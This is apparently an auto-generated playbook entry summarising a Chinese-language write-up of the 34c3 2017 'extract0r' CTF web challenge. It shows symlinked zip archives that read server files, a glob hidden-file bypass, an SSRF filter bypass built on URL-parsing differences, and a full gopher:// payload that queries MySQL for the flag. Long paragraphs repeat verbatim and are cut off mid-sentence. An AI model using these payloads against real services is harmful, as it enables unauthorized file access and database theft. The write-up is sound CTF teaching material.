# 34c3-2017-extract0r

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DFA34955B69F47A3`
> Repository: shimmeris/CTF-Web-Challenges
> Original path: SSRF/34c3-2017-extract0r/writeup/README.md
> Source: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/SSRF/34c3-2017-extract0r/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** CTF Web Challenges
**Difficulty:** 

## Description

首先题目会对我们提供的 URL 进行一些校验然后访问，并进行解压。因此可以借助压缩文件可以包含链接文件的特性来进行列目录或读取文件的操作。 尝试列目录，在 VPS 上生成 payload，另外需要注意我们提供的 URL 必须是域名，题目会过滤掉 URL 中的数字，意味着不能通过 IP 访问 提交请求后，页面返回了 we have deleted some folders from your archive for security reasons with our cyber-enabled filtering system! 点击 cyber-enabled filtering system 给出如下代码： 题目会移除所有不是文件的的东西，比如目录。因此可通过 ln -s /var/www/html/index.php 之类读文件，但无法列目录。 但在 http://php.net/manual/en/function.glob.php 中可以看到： glob 函数不会列出隐藏文件，借此特性便能绕过 filter 列目录，简单的将 root 重命名为 .root 即可 成功列目录 然后在 /home/extract0r 可以找到 create_a_backup_of_my_supersecret_flag.sh，其中发现 flag 在数据库中，且创建了一个空密码的用户

## Concept

首先题目会对我们提供的 URL 进行一些校验然后访问，并进行解压。因此可以借助压缩文件可以包含链接文件的特性来进行列目录或读取文件的操作。 尝试列目录，在 VPS 上生成 payload，另外需要注意我们提供的 URL 必须是域名，题目会过滤掉 URL 中的数字，意味着不能通过 IP 访问 提交请求后，页面返回了 we have deleted some folders from your archive for security reasons with our cyber-enabled filtering system! 点击 cyber-enabled filtering system 给出如下代码： 题目会移除所有不是文件的的东西，比如目录。因此可通过 ln -s /var/www/html/index.php 之类读文件，但无法列目录。 但在 http://php.net/manual/en/function.glob.php 中可以看到： glob 函数不会列出隐藏文件，借此特性便能绕过 filter 列目录，简单的将 root 重命名为 .root 即可 成功列目录 然后在 /home/extract0r 可以找到 create_a_backup_of_my_supersecret_flag.sh，其中发现 flag 在数据库中，且创建了一个空密码的用户

## Objective

Reproduce the documented solution for 34c3-2017-extract0r and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 解压
- 解压 (command 2)
- 解压 (command 3)
- SSRF bpass

## Tools

curl, python, file

## Phases

### analysis: 解压

首先题目会对我们提供的 URL 进行一些校验然后访问，并进行解压。因此可以借助压缩文件可以包含链接文件的特性来进行列目录或读取文件的操作。 尝试列目录，在 VPS 上生成 payload，另外需要注意我们提供的 URL 必须是域名，题目会过滤掉 URL 中的数字，意味着不能通过 IP 访问 提交请求后，页面返回了 we have deleted some folders from your archive for security reasons with our cyber-enabled filtering system! 点击 cyber-enabled filtering system 给出如下代码： 题目会移除所有不是文件的的东西，比如目录。因此可通过 ln -s /var/www/html/index.php 之类读文件，但无法列目录。 但在 http://php.net/manual/en/function.glob.php 中可以看到： glob 函数不会列出隐藏文件，借此特性便能绕过 filter 列目录，简单的将 root 重命名为 .root 即可 成功列目录 然

```bash
ln -s / root
zip -y 1.zip root
```

### analysis: 解压 (command 2)

首先题目会对我们提供的 URL 进行一些校验然后访问，并进行解压。因此可以借助压缩文件可以包含链接文件的特性来进行列目录或读取文件的操作。 尝试列目录，在 VPS 上生成 payload，另外需要注意我们提供的 URL 必须是域名，题目会过滤掉 URL 中的数字，意味着不能通过 IP 访问 提交请求后，页面返回了 we have deleted some folders from your archive for security reasons with our cyber-enabled filtering system! 点击 cyber-enabled filtering system 给出如下代码： 题目会移除所有不是文件的的东西，比如目录。因此可通过 ln -s /var/www/html/index.php 之类读文件，但无法列目录。 但在 http://php.net/manual/en/function.glob.php 中可以看到： glob 函数不会列出隐藏文件，借此特性便能绕过 filter 列目录，简单的将 root 重命名为 .root 即可 成功列目录 然

```php
function verify($directory) {
    $files = glob($directory . '/*'); 
    foreach($files as $file) {
        if (!is_file($file)) {
            unlink($file);
            @rmdir($file);
        }
    }
}
```

### analysis: 解压 (command 3)

首先题目会对我们提供的 URL 进行一些校验然后访问，并进行解压。因此可以借助压缩文件可以包含链接文件的特性来进行列目录或读取文件的操作。 尝试列目录，在 VPS 上生成 payload，另外需要注意我们提供的 URL 必须是域名，题目会过滤掉 URL 中的数字，意味着不能通过 IP 访问 提交请求后，页面返回了 we have deleted some folders from your archive for security reasons with our cyber-enabled filtering system! 点击 cyber-enabled filtering system 给出如下代码： 题目会移除所有不是文件的的东西，比如目录。因此可通过 ln -s /var/www/html/index.php 之类读文件，但无法列目录。 但在 http://php.net/manual/en/function.glob.php 中可以看到： glob 函数不会列出隐藏文件，借此特性便能绕过 filter 列目录，简单的将 root 重命名为 .root 即可 成功列目录 然

```bash
ln -s / .root
zip -y 1.zip .root
```

### analysis: SSRF bpass

知道 flag 在数据库，又存在能向提供的 URL 发出请求的功能，明显存在 SSRF 在 url.php 中可以看到发出请求的函数 代码逻辑： 1. 使用 parse_url 来解析提供的 URL 为 host, scheme, port, path 等部分 2. 对每一部分进行过滤 3. 解析 host 并检查是否在黑名单内 4. 重新构建 URL 5. 使用 libcurl 发送请求 这里的官方标准解法是使用 ipv6 表示法来表示域名，核心是利用 parse_url 和 libcurl 发包针对 host 解析时的差异。 parse_url 解析 host 为 google.com libcurl 解析为 [abcbcb.cf] 在 rfc3986 中对 host 的定义为 host = IP-literal / IPv4address / reg-name ... A host identified by an Internet Protocol literal address, version 6 or later, is distinguished by enclosin

```php
function clean_parts($parts) {
    // oranges are not welcome here
    $blacklisted = "/[ \x08\x09\x0a\x0b\x0c\x0d\x0e:\d]/";

    if (array_key_exists("scheme", $parts)) {
        $parts["scheme"] = preg_replace($blacklisted, "", $parts["scheme"]);
    }

    if (array_key_exists("user", $parts)) {
        $parts["user"] = preg_replace($blacklisted, "", $parts["user"]);
    }

    if (array_key_exists("pass", $parts)) {
        $parts["pass"] = preg_replace($blacklisted, "", $parts["pass"]);
    }

    if (array_key_exists("host", $parts)) {
        $parts["host"] = preg_replace($blacklisted, "", $parts["host"]);
    }

    return $parts;
}

function get_contents($url) {
    $disallowed_cidrs = [ "{target_ip}/8", "{target_ip}/16", "0.0.0.0/8",
        "{target_ip}/8", "{target_ip}/16", "{target_ip}/8", "{target_ip}/8", 
        "{target_ip}/12", "{target_ip}/16", "{target_ip}/24", "{target_ip}/24",
        "255.255.255.255/32", "{target_ip}/4", "{target_ip}/4", "{target_ip}/24", 
        "{target_ip}/24", "{target_ip}/15",  "{target_ip}/24", "{target_ip}/10" ];

    for ($i = 0; $i < 5; $i++) {
        $url_parts = clean_parts(parse_url($url));

        if (!$url_parts) {
            error("Couldn't parse your url!");
        }

        if (!array_key_exists("scheme", $url_parts)) {
            error("There was no scheme in your url!");
        }

        if (!array_key_exists("host", $url_parts)) {
            error("There was no host in your url!");
        }

        $port = get_port($url_parts);
        $host = $url_parts["host"];

        $ip = gethostbynamel($host)[0];
        if (!filter_var($ip, FILTER_VALIDATE_IP,
            FILTER_FLAG_IPV4|FILTER_FLAG_NO_PRIV_RANGE|FILTER_FLAG_NO_RES_RANGE)) {
            error("Couldn't resolve your host '{$host}' or
                the resolved ip '{$ip}' is blacklisted!");
        }

        foreach ($disallowed_cidrs as $cidr) {
            if (in_cidr($cidr, $ip)) {
                error("That IP is in a blacklisted range ({$cidr})!");
            }
        }

        // all good, rebuild url now
        $url = rebuild_url($url_parts);

        $curl = curl_init();
        curl_setopt($curl, CURLOPT_URL, $url);
        curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($curl, CURLOPT_MAXREDIRS, 0);
        curl_setopt($curl, CURLOPT_TIMEOUT, 3);
        curl_setopt($curl, CURLOPT_CONNECTTIMEOUT, 3);
        curl_setopt($curl, CURLOPT_RESOLVE, array($host . ":" . $port . ":" . $ip)); //加一条缓存，防止dns rebinding
        curl_setopt($curl, CURLOPT_PORT, $port);

        ...
    }
}
```

**Expected:** http://foo@[abcbcb.cf]@google.com:3306/
...
http://foo@localhost:foo@google.com:3306/

### analysis: SSRF 攻击 MySQL

绕过了 SSRF 对 localhost 的限制，即可直接攻击 MySQL，但由于 curl 返回的数据需要能被解压，因此需要把查出来的数据构造为压缩格式。 使用 m4st3r_ov3rl0rd 登录，然后执行 use flag;select flag from flag; 获得 flag 有了 flag 接下来需要将其变为压缩格式 上面的 PoC 先创建一个 zip 文件，并填充有字符串 100*"B"。在这个基础上，利用我们的 SQL 查询出来的 flag 替换掉这个字符串。最终 select 出来即为 zip 文件。（7z 即使文件 CRC 校验错误，部分字段异常，也能成功解压） 使用 exp 生成最终 payload：

```python
flag_dummy = b"B"*100

payload = zip_tools.create_zip(b"gimme_flag", flag_dummy)

prefix = bytes(payload.split(flag_dummy)[0])
suffix = bytes(payload.split(flag_dummy)[1])

sql_cmd = b"select concat(cast(0x" + hexlify(prefix) + b" as binary), rpad(flag, 100, 'A'), cast(0x" + hexlify(suffix) + b" as binary)) from flag.flag-- -"
```

**Expected:** gopher://foo@[abcbcb.cf]@yolo.com:3306/A%48%00%00%01%85%a6%3f%20%00%00%00%01%21%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%6d%34%73%74%33%72%5f%6f%76%33%72%6c%30%72%64%00%00%6d%79%73%71%6c%5f%6e%61%74%69%76%65%5f%70%61%73%73%77%6f%72%64%00%00%4c%01%00%00%03%73%65%6c%65%63%74%20%63%6f%6e%63%61%74%28%63%61%73%74%28%30%78%35%30%34%62%30%33%30%34%30%61%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%36%34%30%30%30%30%30%30%36%34%30%30%30%30%30%30%30%61%30%30%30%30%30%30%36%37%36%39%36%64%36%64%36%35%35%66%36%36%36%63%36%31%36%37%20%61%73%20%62%69%6e%61%72%79%29%2c%20%72%70%61%64%28%66%6c%61%67%2c%20%31%30%30%2c%20%27%41%27%29%2c%20%63%61%73%74%28%30%78%35%30%34%62%30%31%30%32%31%65%30%33%30%61%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%36%34%30%30%30%30%30%30%36%34%30%30%30%30%30%30%30%61%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%30%36%37%36%39

## Source

- Repository: `shimmeris/CTF-Web-Challenges`
- Path: `SSRF/34c3-2017-extract0r/writeup/README.md`
- Commit: `ba741a2d18bd624b420e3b69874eed337578f91f`
- URL: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/SSRF/34c3-2017-extract0r/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
